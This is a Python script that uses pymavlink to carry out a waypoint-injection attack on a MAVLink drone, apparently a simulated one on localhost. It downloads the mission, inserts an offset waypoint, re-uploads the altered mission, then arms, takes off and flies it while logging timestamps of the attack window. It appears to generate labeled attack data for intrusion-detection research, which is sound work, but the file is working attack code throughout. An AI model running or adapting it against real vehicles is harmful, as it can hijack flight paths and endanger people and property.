#!/usr/bin/env python3
"""Fly an injection scenario over a single proven-reliable tcp:5762
connection, recording precise wall-clock timing of the injection burst
so the attack window can be labeled directly (same reliable method used
for the jamming scenario), without depending on packet capture."""
import sys
import time
import json
from pymavlink import mavutil, mavwp

IDX = int(sys.argv[1])
ALT_OFFSET = float(sys.argv[2])
LATLON_OFFSET = float(sys.argv[3])
TIMELINE_OUT = sys.argv[4]

def wait_ack(mav, cmd, timeout=10):
    t0 = time.time()
    while time.time() - t0 < timeout:
        ack = mav.recv_match(type='COMMAND_ACK', blocking=True, timeout=timeout)
        if ack and ack.command == cmd:
            return ack
    return None

def main():
    timeline = {}
    print("[+] Connecting to tcp:localhost:5762 ...")
    mav = mavutil.mavlink_connection('tcp:localhost:5762', source_system=255)
    mav.wait_heartbeat(timeout=60)
    timeline['boot_anchor_unix'] = time.time()
    print(f"[+] Heartbeat received (system {mav.target_system}) at {timeline['boot_anchor_unix']}")
    print("[+] Settling 20s for EKF to fully converge post-reboot...")
    time.sleep(20)
    mav.mav.request_data_stream_send(mav.target_system, mav.target_component,
        mavutil.mavlink.MAV_DATA_STREAM_ALL, 4, 1)

    timeline['injection_start_unix'] = time.time()

    mav.mav.mission_request_list_send(mav.target_system, mav.target_component)
    msg = mav.recv_match(type=['MISSION_COUNT'], blocking=True, timeout=10)
    count = msg.count
    print(f"[+] Mission count: {count}")

    lat, lon, alt = [], [], []
    for i in range(count):
        mav.mav.mission_request_int_send(mav.target_system, mav.target_component, i)
        item = mav.recv_match(type=['MISSION_ITEM_INT'], blocking=True, timeout=10)
        lat.append(1e-7 * item.x)
        lon.append(1e-7 * item.y)
        alt.append(item.z)

    insert_lat = (lat[IDX-1] + lat[IDX]) / 2 + LATLON_OFFSET
    insert_lon = (lon[IDX-1] + lon[IDX]) / 2 + LATLON_OFFSET
    insert_alt = (alt[IDX-1] + alt[IDX]) / 2 + ALT_OFFSET
    print(f"[!] Injecting at idx={IDX}: lat={insert_lat:.7f} lon={insert_lon:.7f} alt={insert_alt:.1f}")

    lat.insert(IDX, insert_lat)
    lon.insert(IDX, insert_lon)
    alt.insert(IDX, insert_alt)

    seq = 0
    frame = mavutil.mavlink.MAV_FRAME_GLOBAL_RELATIVE_ALT
    wp = mavwp.MAVWPLoader()
    for i in range(len(lat)):
        wp.add(mavutil.mavlink.MAVLink_mission_item_message(
            mav.target_system, mav.target_component, seq, frame,
            mavutil.mavlink.MAV_CMD_NAV_WAYPOINT, 0, 0, 0, 10, 0, 0,
            lat[i], lon[i], alt[i]))
        seq += 1

    mav.waypoint_clear_all_send()
    mav.waypoint_count_send(wp.count())
    for i in range(wp.count()):
        m = mav.recv_match(type=['MISSION_REQUEST'], blocking=True, timeout=10)
        mav.mav.send(wp.wp(m.seq))
    ack = mav.recv_match(type='MISSION_ACK', blocking=True, timeout=10)
    print(f"[+] Injection upload ack: {ack}")
    timeline['injection_end_unix'] = time.time()

    print("[+] Mode GUIDED, arm, takeoff...")
    flight_start_unix = time.time()
    timeline['flight_start_unix'] = flight_start_unix
    mav.set_mode_apm('GUIDED')
    time.sleep(2)
    mav.mav.command_long_send(mav.target_system, mav.target_component,
        mavutil.mavlink.MAV_CMD_COMPONENT_ARM_DISARM, 0, 1, 0, 0, 0, 0, 0, 0)
    wait_ack(mav, mavutil.mavlink.MAV_CMD_COMPONENT_ARM_DISARM)
    t0 = time.time()
    while time.time() - t0 < 15:
        hb = mav.recv_match(type='HEARTBEAT', blocking=True, timeout=5)
        if hb and (hb.base_mode & mavutil.mavlink.MAV_MODE_FLAG_SAFETY_ARMED):
            break
    print("[+] ARMED")

    mav.mav.command_long_send(mav.target_system, mav.target_component,
        mavutil.mavlink.MAV_CMD_NAV_TAKEOFF, 0, 0, 0, 0, 0, 0, 0, 20)
    wait_ack(mav, mavutil.mavlink.MAV_CMD_NAV_TAKEOFF)
    t0 = time.time()
    while time.time() - t0 < 40:
        pos = mav.recv_match(type='GLOBAL_POSITION_INT', blocking=True, timeout=5)
        if pos and pos.relative_alt / 1000.0 >= 15:
            break
    print("[+] Airborne")

    mav.mav.command_long_send(mav.target_system, mav.target_component,
        mavutil.mavlink.MAV_CMD_DO_SET_MISSION_CURRENT, 0, 1, 0, 0, 0, 0, 0, 0)
    time.sleep(1)
    mav.set_mode_apm('AUTO')
    print("[+] AUTO -- flying mission with injected waypoint...")

    t0 = time.time()
    last_seq = -1
    max_seq = 0
    item_times = {}
    while time.time() - t0 < 240:
        msg = mav.recv_match(type=['MISSION_CURRENT'], blocking=True, timeout=5)
        if msg and msg.seq != last_seq:
            now = time.time()
            print(f"[+] Mission item: {msg.seq} (t={now:.3f})")
            item_times[msg.seq] = now
            last_seq = msg.seq
            max_seq = max(max_seq, msg.seq)
        if max_seq >= IDX + 4 or max_seq >= 23:
            break
    timeline['item_times_unix'] = item_times

    print(f"[+] Ending at item {max_seq}, commanding RTL...")
    mav.set_mode_apm('RTL')
    t0 = time.time()
    while time.time() - t0 < 90:
        hb = mav.recv_match(type='HEARTBEAT', blocking=True, timeout=5)
        if hb and not (hb.base_mode & mavutil.mavlink.MAV_MODE_FLAG_SAFETY_ARMED):
            print("[+] Landed and disarmed")
            break

    timeline['idx'] = IDX
    timeline['insert_alt'] = insert_alt
    with open(TIMELINE_OUT, 'w') as f:
        json.dump(timeline, f, indent=2)
    print(f"[+] Timeline saved: {timeline}")
    print(f"\n=== INJECTION FLIGHT COMPLETE (idx={IDX}, alt={insert_alt:.1f}) ===")

if __name__ == '__main__':
    main()
